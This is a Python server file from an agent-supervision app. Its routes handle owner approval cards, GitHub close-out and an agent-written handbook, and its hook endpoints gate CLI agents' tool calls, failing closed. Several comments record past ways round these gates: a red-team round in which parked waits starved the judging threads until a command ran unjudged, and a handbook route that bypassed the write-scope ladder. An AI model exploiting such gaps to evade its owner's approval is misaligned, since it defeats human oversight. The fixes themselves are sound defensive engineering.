            if (rv := st.get_review(rid)) and rv.get('Status') in ('pending', 'held') and not card.press_failed(rv): st.review_act_failed(rid, str(e), ACTOR)
            else: st._review_changed(rid)
    job = _PRESSES.submit(contextvars.copy_context().run, act)
    while True:
        try: return _card_now(job.result(PRESS_LOOKS), rid)
        except FutureTimeout:
            if not ((rv := st.get_review(rid)) and card.state_of(rv) == 'pressed'): continue
            behind.set()
            if job.done(): continue               # ...it ended as we looked: its own answer
            out = _encoded(_card_now({'ok': False, 'working': True, 'status': rv.get('Status'), 'sent': None}, rid))
            out.headers['Preference-Applied'] = 'respond-async'
            return out


def press_review(st, rid: int, body: DecideBody):
    """The verdict itself lives in verdicts.decide - ONE door, shared with the phone road
    (a 'approve' typed in the notify chat lands the same way this button does)."""
    rv = st.get_review(rid)
    if not rv: raise HTTPException(404, 'review not found')
    from . import card
    from .verdicts import VERB2STATUS, decide as land, stands
    if body.verb not in VERB2STATUS: raise HTTPException(422, 'bad verb')
    from .proposals import unlike_shown
    if (changed := unlike_shown(rv, body.shown, body.verb, st)): return changed
    # ...ONE PRESS ROAD FOR EVERY CARD (walk 8, 2026-11-20): a turn's held steps are one card whose press runs each step through this same door,
    # in order, stopping at the first that fails - never a road of its own (it was /api/reviews/steps)
    if body.approve_system:
        if body.verb != 'approve' or body.always or not body.shown or body.fields or body.final_text or demo.enabled():
            raise HTTPException(409, 'Show the current system and command before approving')
    # Approve once carries the same displayed commands as a reusable approval.
    if body.approve_system or (body.verb == 'approve' and body.shown_steps):
        selected = {rid: body.shown}
        for step in body.steps or []:
            if step == rid: continue
            drawn = body.shown_steps.get(str(step))
            if not drawn or unlike_shown(st.get_review(step), drawn, 'approve', st):
                raise HTTPException(409, 'One of the steps changed')
            selected[step] = drawn
        if body.approve_system:
            from . import systemaccess
            with systemaccess.choice(selected):
                return press_review(st, rid, body.model_copy(update={'approve_system': False, 'shown_steps': {}}))
    if body.steps:
        from . import shellgate
        if body.verb not in ('approve', 'reject'): raise HTTPException(422, 'held steps are approved or dismissed')
        try: return shellgate.approve_steps(st, [rid, *[i for i in body.steps if i != rid]], land, ACTOR, body.verb, always=body.always)
        except ValueError as e: raise HTTPException(422, str(e))
    # ...in the demo a card can be put down and never sent (demo.refuse_verdict - the path alone cannot tell Dismiss from Send)
    if (why := demo.refuse_verdict(body.verb, rv.get('Kind'))):
        demo.refused(st, f'/api/reviews/{rid}/decide', why)
        return JSONResponse({'detail': why, 'demo': True}, status_code=403)
    if body.verb == 'close_unsent' and rv.get('Kind') == 'action': raise HTTPException(422, 'a proposal is rejected, not closed without sending')
    # ...A REPLY THE THREAD MOVED UNDER DOES NOT GO ON THIS PRESS (PW-239), AND NOTHING IS WRITTEN IN ITS PLACE: he is answered what arrived, from
    # the store alone, his own words kept on the card (locked rule 11) - a side model here drafted a new reply inside his press, its errors
    # swallowed (the plan check, 2026-12-10). The card is pinned to the thread as he has now been shown it, so his next press is his yes to
    # exactly what it shows; what is written for what arrived is a new card, its agent's. Never in the demo: nothing arrives there
    if body.verb in ('approve', 'edit') and rv.get('Kind') != 'action' and not demo.enabled() and not card.doubt(rv):
        rv, moved, latest = stands(st, rv)             # ...an agent's card goes on this press, as shown
        if moved:
            yours = str(body.final_text or '').strip()
            if (mine := bool(yours) and yours != str(rv.get('DraftText') or '').strip()):
                from .store import his_edit
                st.hold_review_edit(rid, {**his_edit(rv), 'text': yours})
            tid = rv.get('TaskId')
            st.pin_review_context(rid, rv['MessageId'] if tid or not latest else latest['MessageId'], operations.message_revision(st, tid) if tid else rv.get('ContextRevision'))
            return {'ok': False, 'status': 'pending', 'sent': None, 'stale': True,
                    'latest': ({'MessageId': latest.get('MessageId'), 'FromName': latest.get('FromName'), 'FromEmail': latest.get('FromEmail'),
                                'SentAt': latest.get('SentAt'), 'preview': str(latest.get('BodyText') or '')[:1500]} if latest else None),
                    'send_error': ('A new message arrived after this draft. Nothing was sent. ' + ('Your words are kept as you wrote them. ' if mine else '')
                                   + f"Read it, then {buttons.label('approve')} sends this as it stands.")}
    # ...ITS CARD DRAWN ONCE, AS THE PRESS LEFT IT (chatlog.filing): its claim, its send and its settle each moved the card, and the chat's worker
    # drew it once, twice or three times between them - a Send cost 315 to 377 statements, run to run
    from .chatlog import filing
    with (filing(st, rv['TaskId']) if rv.get('TaskId') else contextlib.nullcontext()):
        return land(st, rv, body.verb, body.final_text, body.note, ACTOR, cc=body.cc, reply_text=body.reply_text, anyway=body.anyway, fields=body.fields,
                    bcc=body.bcc, subject=body.subject, closes=body.closes, always=body.always,
                    **({'signature_art': body.signature_art} if body.signature_art else {}))

# A BULK CARD (bulkcard.py): one press does every act on it, by each act's own road, in the background - its progress read here, drawn as a bar.
# The owner's alone: no agent door (guard.AGENT_WRITES) lists it
class BatchRunBody(BaseModel):
    approve_system: bool = False
    skip: list[int] = []
    shown: dict = {}      # shown: {row id: what the card drew of it} (bulkcard.unlike_drawn)
    anyway: bool = False  # Send anyway: past deliveries nobody can confirm

@app.post('/api/reviews/batch/{key}/run')
def batch_run(key: str, body: BatchRunBody):
    from . import bulkcard
    if body.approve_system and (not body.shown or demo.enabled()): raise HTTPException(409, 'Show the selected commands first')
    try: return bulkcard.run(store, key, body.skip, ACTOR, drawn=body.shown, approve_system=body.approve_system, anyway=body.anyway)
    except bulkcard.StartFailed as e: return JSONResponse({'detail': str(e), 'run_id': e.run_id}, status_code=409)
    except ValueError as e: raise HTTPException(409, str(e))

@app.get('/api/reviews/systems/{tid}')
def system_activity(tid: int):
    from . import systemaccess
    return systemaccess.history(store, tid)


@app.post('/api/reviews/systems/{tid}/{decision}/end')
def end_system_access(tid: int, decision: str):
    from . import systemaccess
    return {'ended': systemaccess.end(store, tid, decision)}


@app.post('/api/reviews/activity/{key}/{attempt}/stop')
def stop_activity(key: str, attempt: str):
    from . import commandrun
    commandrun.stop(store, key, attempt)
    return {'ok': True}


@app.get('/api/reviews/batch/{key}')
def batch_state(key: str):
    "The run of bulk card `key` as it stands, and each of its rows as its card IS (card.view_set)."
    from . import bulkcard, card
    return {**bulkcard.state(store, key), 'views': card.view_set(store, bulkcard.rows(store, key))}

@app.post('/api/reviews/batch/{key}/cancel')
def batch_cancel(key: str, run_id: str | None = None):
    from . import bulkcard
    return bulkcard.cancel(store, key, run_id)

@app.post('/api/reviews/batch/{key}/dismiss')
def batch_dismiss(key: str):
    "His Dismiss on a bulk card: every row that waits dismissed, as a single card's Dismiss does (bulkcard.dismiss)."
    from . import bulkcard
    return bulkcard.dismiss(store, key, ACTOR)

@app.get('/api/reviews/{rid}/closeout')
def closeout_state(rid: int):
    """What the close-out card should offer RIGHT NOW, read from GitHub (ghcloseout.assess): the pull request's state
    under this repository's rules, whether Close out may merge, why not, and the other buttons that fit."""
    from . import ghcloseout, proposals
    rv = store.get_review(rid)
    if not rv or rv.get('Kind') != 'action' or proposals._action(rv) not in proposals.CLOSEOUT: raise HTTPException(404, 'no close-out here')
    p = json.loads(rv.get('DraftText') or '{}')
    if p.get('action') == 'close_item':                  # a tracker item: where it stands now, and whether a move to done is there to make
        from . import trackers
        return trackers.assess(store, p)
    if p.get('action') != 'merge_pr': return {'state': 'open', 'ok': True, 'reason': '', 'note': '', 'offers': []}
    try: seen = ghcloseout.assess(store, p['repo'], int(p['number']))
    # FAIL CLOSED: an unreadable GitHub was drawn as a live Close out, and a token that could not see the repo merged into a 404
    except Exception as e:
        from . import say
        logger.warning(f'close-out rv{rid}: GitHub was not read - {e!r}')
        return {'state': 'unknown', 'ok': False, 'reason': say.unread('GitHub', e), 'note': '', 'offers': []}
    return {k: v for k, v in seen.items() if k != 'pr'}

@app.post('/api/reviews/{rid}/closeout/{act}')
def closeout_act(rid: int, act: str):
    """The close-out card's other buttons: Update branch (GitHub merges the base into the pull request) and Re-run
    checks (the failed Actions jobs on its head). Neither closes anything - the card is read again afterwards."""
    from . import ci, github, ghcloseout, proposals
    rv = store.get_review(rid)
    if not rv or proposals._action(rv) != 'merge_pr' or act not in ('update', 'rerun'): raise HTTPException(404, 'nothing to do here')
    p = json.loads(rv.get('DraftText') or '{}')
    seen = ghcloseout.assess(store, p['repo'], int(p['number']))
    if act not in seen['offers']: raise HTTPException(422, f"{'Update branch' if act == 'update' else 'Re-run checks'} is not offered for this pull request now")
    tok = ci._conn(store, p['repo'])['Secret']
    try:
        if act == 'update': said = f"Update branch: {github.update_branch(tok, p['repo'], int(p['number']), seen['pr'].get('sha'))}"
        else:
            n = github.rerun_failed(tok, p['repo'], seen['pr']['sha'])
            # ...none of the red checks is a GitHub Actions run (another CI's status): nothing re-ran, and nothing will pass by waiting
            if not n:
                try: red = ', '.join(f['name'] or '?' for f in github.checks(tok, p['repo'], seen['pr']['sha'])['failed'])
                except Exception: red = ''
                raise HTTPException(422, f"Nothing was re-run: no GitHub Actions run failed on this commit{f' - {red} runs elsewhere; re-run it there' if red else ''}")
            from .timewords import plural
            said = f"Re-ran the failed checks on {plural(n, 'workflow run')}"
    except github.Refused as e:
        github.learn(tok, p['repo'], e, cross=act == 'update' and not seen['pr'].get('same_repo', True)); raise HTTPException(422, str(e))
    except (RuntimeError, requests.RequestException) as e: raise HTTPException(422, str(e))
    if rv.get('TaskId'): store.add_comment(rv['TaskId'], ACTOR, 'human', f"{said} - {p['repo']}#{p['number']}. Press {buttons.label('approve', 'action')} again once the checks pass.")
    return {'ok': True, 'said': said}

class GithubRouteBody(BaseModel):
    repo: str
    connector_id: int
    previous: int


@app.post('/api/github/route')
def github_route(body: GithubRouteBody, request: Request):
    _owner_only(request, 'Only the owner can choose a GitHub connection.')
    from . import githubroute
    try: githubroute.choose(store, body.repo, body.connector_id, body.previous)
    except ValueError as exc: raise HTTPException(409, str(exc))
    return {'ok': True}


@app.get('/api/github/closeout-check')
def closeout_check():
    """For the GitHub card: per followed repository, each close-out act the settings turn on and whether the token may."""
    from . import ghcloseout
    try: return {'data': ghcloseout.check(store)}
    except RuntimeError as e: raise HTTPException(422, str(e))

@app.get('/api/tasks/{tid}/proof')
def task_proof(tid: int):
    """The evidence behind a task: files git says moved, the test run the session actually
    performed, CI on its pull request, attempts and timings - plus what is MISSING, said
    plainly, so a thin card is never mistaken for a clean one."""
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    from . import proof
    return proof.gather(store, tid)

@app.get('/api/tasks/{tid}/work')
def task_work(tid: int, diff: bool = False):
    """Said and did, for the task page: the agent's own list and tool in hand (witness), the files
    it wrote with git's +/- per file (proof.review), and where the task came from - the two
    halves side by side so a disagreement is seen BEFORE the review, not after."""
    t = store.get_task(tid)
    if not t: raise HTTPException(404, 'task not found')
    from . import proof
    sess = hub_term.session_for(tid)
    wit = getattr(sess, 'witness', None)             # a demo replay has none
    work = wit.snapshot(sess.files(), sess.cwd, (sess.tail(1) or [''])[-1]) if wit else None
    rev = {}
    if diff:
        try: rev = proof.review(store, tid) or {}
        except Exception as e: logger.debug(f'work review for {tid}: {e}')
    by_path = {f.get('path'): f for f in (rev.get('files') or [])}
    files = [{**f, 'added': by_path.get(f['path'], {}).get('added'), 'removed': by_path.get(f['path'], {}).get('removed')} for f in (work or {}).get('files', [])]
    for p, f in by_path.items():                        # git saw it, the witness did not: still DID
        if p not in {x['path'] for x in files}: files.append({'path': p, 'n': 0, 'last': None, 'late': False, 'added': f.get('added'), 'removed': f.get('removed')})
    d = store.task_detail(tid); m0 = (d.get('messages') or [None])[0] or {}
    approved = next((r for r in d.get('reviews') or [] if r.get('Status') in ('approved', 'sent')), None)
    prov = {'from': ' · '.join(x for x in (m0.get('Channel'), m0.get('FromName') or m0.get('FromEmail')) if x) or t.get('Source') or '',
            'kind': t.get('Kind') or '', 'by': (sess.agent if sess else '') or t.get('RunAgent') or '',
            'approved': (approved or {}).get('UpdatedAt') or (approved or {}).get('CreatedAt'), 'status': t.get('Status')}
    return {'work': work, 'files': files, 'prov': prov, 'diffstat': {'added': rev.get('added'), 'removed': rev.get('removed')},
            'session': {'sid': sess.sid, 'alive': sess.alive, 'agent': sess.agent, 'cli': hub_term.cli_of(sess.argv), 'started': sess.started, 'cwd': sess.cwd} if sess else None}

@app.get('/api/tasks/{tid}/swarm')
def task_swarm(tid: int):
    "What each helper of this task's swarm is doing and has done (swarmview) - the strip over its box."
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    from . import general, swarm, swarmview
    return swarmview.read(store, tid, general.working(store, tid)) | {'charter': swarm.charter(store.get_task(tid))}


@app.get('/api/tasks/{tid}/record')
def task_record(tid: int):
    """Everything each session did and thought, one shape for every CLI and the general agent (sessionrecord) -
    what the Agent work card draws: the result once, then what it decided, changed, planned and wrote, then every step."""
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    from . import sessionrecord
    return sessionrecord.record(store, tid)


@app.post('/api/hooks/claude/ask')
async def cli_hook_ask(payload: dict, request: Request = None):
    """Claude's AskUserQuestion, BEFORE it draws its form (hooks.ask): his one questions card, and the call waits at it on the permits' threads
    for his answer - this hook's reply. Not a pane of ours: {}, Claude's own form."""
    from . import hooks
    payload = payload if isinstance(payload, dict) else {}
    t = hooks._pane(payload, 'claude')
    no = lambda why: {'hookSpecificOutput': {'hookEventName': 'PreToolUse', 'permissionDecision': 'deny', 'permissionDecisionReason': why}}
    def go():
        try: return hooks.ask(payload)
        except Exception as e:
            logger.warning(f'ask hook failed: {e}'); return no(f'Your questions were not put to the owner ({type(e).__name__}) - ask them again.') if t else {}
    return await _parked(request, int(getattr(t, 'task_id', 0) or 0), go, lambda: no(f'{PARK_MAX} asks of this task already wait for the owner - ask again once one is answered.'))


@app.post('/api/hooks/claude/reason')
def cli_hook_reason(payload: dict):
    """Before one of our sessions uses a Reason Network tool (hooks.reason): a message to someone the owner does not trust is
    refused, and ask_user is held here as the owner's approval card. {} - and any error - leaves the call to Claude and Reason."""
    from . import hooks
    try: return hooks.reason(payload if isinstance(payload, dict) else {})
    except Exception as e:
        logger.debug(f'reason network hook ignored: {e}'); return {}


@app.post('/api/hooks/claude/browser')
async def cli_hook_browser(payload: dict, sid: str = '', task: str = '', own: str = '', request: Request = None):
    """Before one of our sessions runs a shell command (hooks.browser -> browsergate.check): a browser act that can't be undone is
    refused and held on the task for the owner's press. On the gate's own threads (_GATE_POOL) - a snapshot and a model verdict take
    seconds, and on anyio's shared forty they would queue behind every other sync route. A judging that fails or does not answer in
    time holds a step of one of our sessions (_judged, hooks.unjudged) - it never lets it through."""
    from . import hooks
    payload = payload if isinstance(payload, dict) else {}
    # ...the user-wide copy of a call a pane's own gate judges (hooks.gate_hold): judged once, by the copy that fails closed
    if not (sid or task or own) and hooks.own_gate(payload): return {}
    out = await _judged(lambda: hooks.browser(payload, sid=sid, task=task, own=bool(own)),       # sid: a general chat's own hook (hooks.browser_settings)
                        hooks.GATE_WAIT, lambda why: hooks.unjudged(payload, sid, task, why, own=bool(own)))
    # ...HELD, THE CALL WAITS HERE FOR HIS PRESS (presswait), parked on the permits' threads: his Approve lets it run, his Dismiss is its answer
    # ...as does one made while a card of its task waits (`wait_behind`): it is judged once that card is settled, then waits at its own if it is held
    later = isinstance(out, dict) and out.get('wait_behind')
    if isinstance(out, dict) and (out.get('wait') or out.get('hold') or later):
        bare = {k: v for k, v in out.items() if k not in hooks.OURS}
        go = partial(hooks.behind, payload, sid, task, bool(own), out.get('behind') or ()) if later else partial(hooks.pressed, payload, out.get('wait'), out, sid, task)
        full = (lambda: hooks.unjudged(payload, sid, task, f'{PARK_MAX} calls of this task already wait for the owner', own=bool(own))) if later else (lambda: bare)
        return await _parked(request, int(out.get('task') or 0), go, full)
    return out


@app.post('/api/hooks/claude/floor')
def cli_hook_floor(payload: dict, task: int, request: Request):
    """A stranger's session asks, before every tool call, whether the floor allows it (floor.check). An error here is a
    non-2xx, and the hook's onFailure: block refuses the call - this door fails closed. Only the session's OWN task asks."""
    from . import floor, hooks, workerstate as ws
    _own_task_only(request, task)
    payload = payload if isinstance(payload, dict) else {}
    out = floor.check(payload, task, store)
    why = (out.get('hookSpecificOutput') or {}).get('permissionDecisionReason') if out else ''
    if why:
        # on the task, under Taskuary's own run (hooks.run_sid - Claude's id would be dropped as another run's): the refusal
        # is the owner's to see. A failed note must not turn the deny into an error the agent reads as something else.
        try: ws.record(store, task, hooks.run_sid(payload, task), 'floor_denied', text=f"{payload.get('tool_name') or 'a tool'}: {why}", source='floor')
        except Exception as e: logger.warning(f'floor denial on task {task} not recorded: {e}')
    return out


# A hook writes the store, and run on the loop it froze every pane, socket and screencast whenever another thread held
# the store's lock (P16, measured: p99 45-60 ms, max 2 s, and a hook past curl's 3 s was dropped). So it runs off the
# loop - on ONE worker, in arrival order, exactly as the loop used to serialise them: a PermissionRequest and the
# PostToolUse that closes it, a Stop and the next UserPromptSubmit, must never overtake each other the way a pool can.
from functools import partial
_HOOK_WORKER = ThreadPoolExecutor(max_workers=1, thread_name_prefix='cli-hook')


# A permit can wait days for the owner, so EACH WAIT HAS A THREAD OF ITS OWN, never a place in a pool: on anyio's shared 40, forty waiting
# strangers would starve every other sync route, and on a pool of 64 the next agent's call behind 64 waiting cards never ran, its card never
# raised and nothing said (2026-12-22, the shape clipool's six had). A waiting thread costs a stack; how many agents work is ingest.has_room's
class _Waits:
    "An executor (submit) with no limit: a daemon thread for each call, gone when it ends."
    def submit(self, f, *a, **k):
        from concurrent.futures import Future
        fut = Future()
        def run():
            if not fut.set_running_or_notify_cancel(): return
            try: out = f(*a, **k)
            except BaseException as e: fut.set_exception(e)
            else: fut.set_result(out)
        threading.Thread(target=run, daemon=True, name='permit').start()
        return fut
_PERMIT_POOL = _Waits()
# ...AND THE GATE JUDGES ON THREADS NO WAIT CAN TAKE (red team round 6: waits parked on the one pool filled it, the gate's judging queued
# behind them until the hook's curl gave up - and the command ran). A wait parks on the permits' threads, at most PARK_MAX to a task; a
# judging runs on the gate's, and one with no answer in time is a refusal, never a let-through (_judged)
_GATE_POOL = ThreadPoolExecutor(max_workers=32, thread_name_prefix='gate')
# ...AND AN AGENT'S TOOL CALL RUNS ON THREADS THE PAGE'S POLLS NEVER TAKE (real loop r004: its calls answered in 6-15 s while anyio's
# shared 40 ran the rail's and the chat's reads, one so late the CLI's transport gave up on it) - the agent is the work in hand
_TOOL_POOL = ThreadPoolExecutor(max_workers=32, thread_name_prefix='tool')
PARK_MAX = 8
_PARKED, _PARKED_LOCK = {}, threading.Lock()

def _close_permits():
    "Shutdown: each held one lets go at STOP (presswait.hold); the count starts again (one process may start the app again - tests do)."
    with _PARKED_LOCK: _PARKED.clear()

async def _attended(request, go, left=None):
    "go()'s answer, off the permits' threads - its caller hanging up first is written where every wait inside looks (agenttools.LEFT)."
    from .agenttools import LEFT
    left, ctx = left or threading.Event(), contextvars.copy_context()
    ctx.run(LEFT.set, left)
    work = asyncio.wrap_future(_PERMIT_POOL.submit(ctx.run, go))
    async def gone():
        while (await request.receive()).get('type') != 'http.disconnect': pass
        left.set()
    g = asyncio.ensure_future(gone()) if request is not None else None
    try: return await asyncio.shield(work)
    finally: g and g.cancel()

async def _parked(request, tid: int, go, full):
    """go() parked on the permits' threads for task `tid`; full() at once where PARK_MAX of that task's waits already stand there. The
    place is given back when the wait itself ends - never when its caller hangs up, which would leave the thread taken and uncounted."""
    with _PARKED_LOCK:
        if _PARKED.get(tid, 0) >= PARK_MAX: return full()
        _PARKED[tid] = _PARKED.get(tid, 0) + 1
    def run():
        try: return go()
        finally:
            with _PARKED_LOCK:
                if (n := _PARKED.get(tid, 0) - 1) > 0: _PARKED[tid] = n
                else: _PARKED.pop(tid, None)
    return await _attended(request, run)

async def _judged(go, wait: float, held):
    "go() on the gate's own threads. No answer in `wait` seconds, or a judging that failed: held(why) - what a gate that cannot answer says."
    f = _GATE_POOL.submit(go)
    try: return await asyncio.wait_for(asyncio.shield(asyncio.wrap_future(f)), wait)
    # ...a card it files after that stands for his press, no call waiting at it (presswait.wait over at once: its row says so)
    except asyncio.TimeoutError:
        from . import cardrow, presswait
        def late(f):
            r = {} if f.exception() or not isinstance(f.result(), dict) else f.result()
            if r.get('wait'): presswait.wait(r['wait'], gone=lambda: True)
            if r.get('hold') and r.get('task'): cardrow.gone(store, int(r['task']), r['hold'])
        f.add_done_callback(late)
        why = 'it had no answer in time'
    except Exception as e:
        logger.warning(f'the gate failed judging a step - {type(e).__name__}: {e}'); why = 'judging it failed'
    return held(why)

@app.post('/api/hooks/claude/permit')
async def cli_hook_permit(payload: dict, task: int, request: Request):
    """Held on its own thread until the owner answers (hooks.permit). Only the session's OWN task asks. Any error is a
    non-2xx, which the hook's onFailure: block turns into a refusal - never an allow."""
    from . import hooks
    _own_task_only(request, task)
    full = lambda: {'hookSpecificOutput': {'hookEventName': 'PermissionRequest', 'decision': {
        'behavior': 'deny', 'message': f'{PARK_MAX} requests of this task already wait for the owner, so this one is refused. Ask again once one is answered.'}}}
    return await _parked(request, task, partial(hooks.permit, payload if isinstance(payload, dict) else {}, task, store=store), full)

async def _hook_off_loop(f, *args, **kw):
    """Run f on the hook worker. Shielded: a curl that hangs up must not cancel a hook still queued - on the loop it ran
    once its body was read, whoever was still listening."""
    return await asyncio.shield(asyncio.wrap_future(_HOOK_WORKER.submit(partial(f, *args, **kw))))

@app.post('/api/hooks/{cli}')
async def cli_hook(cli: str, request: Request):
    """A CLI's hook fired in a checkout a session of ours works in (hooks.py wires it): the event's
    JSON comes in on the body, the path says which CLI is speaking (claude or codex - same event
    schema, bound to a session of that CLI). Always 200 and quiet - a hook must never trouble the agent."""
    from . import hooks
    if cli not in hooks.HOOKED: return {'bound': False}
    # Anything unreadable is a non-event, including a hook that HUNG UP: hooks.py posts with
    # `curl -s -m 3` so it can never hold the agent, and a server stalled for longer than that
    # outlives the curl - request.body() then raises ClientDisconnect, which is no ValueError and
    # used to escape as a 500 per stall. The agent moved on three seconds ago either way.
    try: payload = json.loads((await request.body()) or b'{}')
    except Exception as e:
        logger.debug(f'claude hook body unreadable: {e}'); return {'bound': False}
    try: return await _hook_off_loop(hooks.receive, payload if isinstance(payload, dict) else {}, cli=cli)
    except Exception as e:
        logger.debug(f'{cli} hook ignored: {e}'); return {'bound': False}

# ── the handbook (handbook.py): what the agents worked out, by topic, open to comment ──────
class HubPostBody(BaseModel):
    title: str; body: str = ''; topic: str = ''; kind: str = 'howto'; author: str | None = None
    why_earned: str | None = None; rev: int | None = None
class HubVerifyBody(BaseModel): evidence: str = ''
class HubPackFile(BaseModel): name: str = ''; data: str = ''         # data: base64, or the data: URL the page's file reader hands over
class HubPackBody(BaseModel): file: HubPackFile; save: bool = False; shown: str = ''; take: list[str] = []; workstream: str = ''
class HubCommentBody(BaseModel): body: str; author: str | None = None

def _hub_actor(request: Request, claimed: str | None = None) -> str:
    """The browser is the owner; an agent token may name its agent without spoofing the owner."""
    from . import guard
    if guard.scope_of(cfg['server'], request.headers) != guard.AGENT: return ACTOR
    return _session_actor(request, request.headers.get('X-Taskuary-Agent') or claimed)

def _require_hub_enabled():
    from . import handbook as hub
    if not hub.enabled(store):
        raise HTTPException(403, hub.OFF)

def _require_hub_write(request: Request):
    from . import guard, scopes
    _require_hub_enabled()
    if guard.scope_of(cfg['server'], request.headers) != guard.AGENT: return
    _as_stranger(request)
    conn = store.get_connector_by_type('handbook')
    if not conn: return
    try: scopes.require(conn, 'hub_write')
    except PermissionError as e:
        store.audit('tool', conn['ConnectorId'], 'run_refused', _hub_actor(request),
                    detail={'type': 'hub_write', 'scope': scopes.scope_of(conn)})
        raise HTTPException(403, str(e))

def _hub_reader(request, lid=None):
    from . import guard, handbook
    if guard.scope_of(cfg['server'], request.headers) != guard.AGENT: return None
    tid = guard.session_tid(cfg['server'], request.headers)
    if not handbook.readable(store, tid): raise HTTPException(403, 'Hub unavailable')
    ws = handbook.scope(store, tid) if tid else ''
    if lid is not None and not handbook.visible(store.lore_get(lid) or {}, ws): raise HTTPException(404, 'no such entry')
    return ws


@app.get('/api/hub')
@app.get('/api/handbook')
def hub_list(request: Request, topic: str = None, q: str = None, kind: str = None, sort: str = 'new', limit: int = 60, status: str = 'live'):
    """The Hub tab. Topics down the side, high-signal posts in the middle,
    written by whichever agent worked it out, and correctable by whoever knows better.
    status=removed lists what the vote or the owner took off - readable, restorable."""
    ws = _hub_reader(request)
    posts = store.lore_posts(topic or None, q or None, max(1, min(limit, 200)), sort,
                             status, kind or None, workstream=ws, words=ws is not None)       # his own search box finds literally, as it did
    # the owner's own vote rides on each row so the arrow can show which way they leaned
    for p in posts: p['MyVote'] = next((v['Delta'] for v in store.lore_votes(p['LoreId']) if v['Actor'] == ACTOR), 0)
    return {'topics': store.lore_topics(status, ws), 'data': posts, 'count': store.lore_count(status, ws)}

# ── A JOB OUT TO ANOTHER TASKUARY, AND ONE IN (hubpack.py): the Hub's entries and the skills picked, as one zip that is also an Obsidian
# vault. Out is his own download; in is shown first (`save` false) and saved by his press on exactly that. Never an agent's call: a pack
# carries how the company works off this computer.
@app.get('/api/hub/pack')
def hub_pack(request: Request, workstream: str = '', skills: str = '', ids: str = '', plan: bool = False, reviewed: str = ''):
    from . import hubpack
    _owner_only(request, "a Hub pack is the owner's to make")
    only = [int(i) for i in ids.split(',') if i.strip().isdigit()] if ids.strip() else None
    if plan:
        got = hubpack.plan(store, workstream, only)
        return {**got, 'pages': [{k: v for k, v in p.items() if not k.startswith('_')} for p in got['pages']]}
    if only is None or (not only and ids != 'none'):
        raise HTTPException(400, 'Select the entries to export, or choose a skills-only pack.')
    try: out = hubpack.export(store, workstream, only, [s for s in skills.split(',') if s.strip()])
    except hubpack.Refused as e: raise HTTPException(400, str(e))
    if len(set(only)) != out['pages'] or sorted(filter(None, reviewed.split(','))) != sorted(out['hashes']): raise HTTPException(409, 'Selection changed. Review the pack again.')
    store.audit('hub', 0, 'exported', ACTOR, detail={'pages': out['pages'], 'skills': len(out['skills']), 'withheld': len(out['withheld'])})
    return Response(out['data'], media_type='application/zip', headers={'Content-Disposition': f'attachment; filename="{out["name"]}"'})

@app.post('/api/hub/pack')
def hub_pack_in(body: HubPackBody, request: Request):
    import base64, binascii
    from . import hubpack
    _owner_only(request, "a Hub pack is the owner's to bring in")
    if body.save:
        _require_hub_enabled()
    try: data = base64.b64decode(re.sub(r'^data:[^,]*,', '', body.file.data.strip()), validate=True)
    except (binascii.Error, ValueError): raise HTTPException(422, 'the picked file was not valid base64')
    try:
        from . import workstreams
        destinations = {w['slug']: w['name'] for w in workstreams.streams(store)}
        if not body.save: return {**hubpack.shown(hubpack.read_in(store, data)), 'destinations': destinations}
        if body.workstream and body.workstream not in destinations: raise hubpack.Refused('Choose an available workstream')
        return {'ok': True, **hubpack.save(store, data, body.shown, body.take, body.workstream)}
    except (hubpack.Refused, OSError) as e: raise HTTPException(400, str(e))

@app.get('/api/hub/about')
def hub_about():
    "The company (JOB.md) and its people (LEARNED.md) the Hub page shows above the systems - read-only, kept where they are written."
    from . import handbook
    return handbook.about(store)

@app.get('/api/hub/{lid}')
@app.get('/api/handbook/{lid}')
def hub_one(lid: int, request: Request):
    _hub_reader(request, lid)
    p = store.lore_get(lid)
    if not p: raise HTTPException(404, 'no such entry')
    return {**p, 'comments': store.lore_comments(lid), 'votes': store.lore_votes(lid), 'revisions': store.lore_revs(lid)}

@app.post('/api/hub/{lid}/verify')
def hub_verify(lid: int, body: HubVerifyBody, request: Request):
    "Checked against evidence, now: it reads as verified until its words change (handbook.verify)."
    from . import handbook as hub
    _require_hub_write(request)
    try: return hub.verify(store, lid, _hub_actor(request), body.evidence)
    except ValueError as e: raise HTTPException(422 if store.lore_get(lid) else 404, str(e))

@app.post('/api/hub')
@app.post('/api/handbook')
def hub_post(body: HubPostBody, request: Request):
    """File an entry. Gated the same way the hub_write tool is, because it is the same act
    through a different door - and this door was the way round the ladder.

    An entry is not a note: the Hub gives it to relevant future agents as company knowledge, so it is
    a claim handed to every future session as company fact. scopes.py classifies that as a WRITE
    for exactly that reason. Only AGENTS are measured against it - the owner writing on the Hub
    tab is the person the ladder exists to protect, not a caller to check."""
    from . import guard, handbook as hub
    _require_hub_write(request)
    if guard.scope_of(cfg['server'], request.headers) == guard.AGENT and len((body.why_earned or '').strip()) < 20:
        raise HTTPException(422, 'agent Hub posts need why_earned: the concrete investigation or reasoning that earned the post')
    try: return hub.post(store, body.title, body.body, body.topic, body.kind,
                         _hub_actor(request, body.author), task_id=guard.session_tid(cfg['server'], request.headers), why_earned=body.why_earned or '', rev=body.rev)
    except ValueError as e: raise HTTPException(422, str(e))

@app.post('/api/hub/{lid}/restore')
@app.post('/api/handbook/{lid}/restore')
def hub_restore(lid: int, request: Request):
    """Back on the Hub - a removed entry that turned out to be right after all."""
    _require_hub_write(request)
    if not store.lore_get(lid): raise HTTPException(404, 'no such entry')
    _hub_reader(request, lid)
    actor = _hub_actor(request)
    from . import recentlydeleted
    store.lore_restore(lid); recentlydeleted.forget_hub(store, lid); store.audit('hub', lid, 'restore', actor)
    return dict(store.lore_get(lid))

@app.post('/api/hub/{lid}/comment')
@app.post('/api/handbook/{lid}/comment')
def hub_comment(lid: int, body: HubCommentBody, request: Request):
    """A comment is how a post gets corrected without being erased. An agent that finds an entry
    wrong says so here, and the next reader sees both."""
    _require_hub_write(request)
    if not store.lore_get(lid): raise HTTPException(404, 'no such entry')
    _hub_reader(request, lid)
    text = ' '.join((body.body or '').split())[:4000]
    if not text: raise HTTPException(422, 'say something')
    cid = store.lore_comment(lid, text, _hub_actor(request, body.author))
    return {'commentId': cid, 'comments': store.lore_comments(lid)}

@app.post('/api/hub/{lid}/vote')
@app.post('/api/handbook/{lid}/vote')
def hub_vote(lid: int, request: Request, up: bool = True, by: str = None):
    """Up or down, one vote per voter - forum rules. The score ranks what the Hub gives
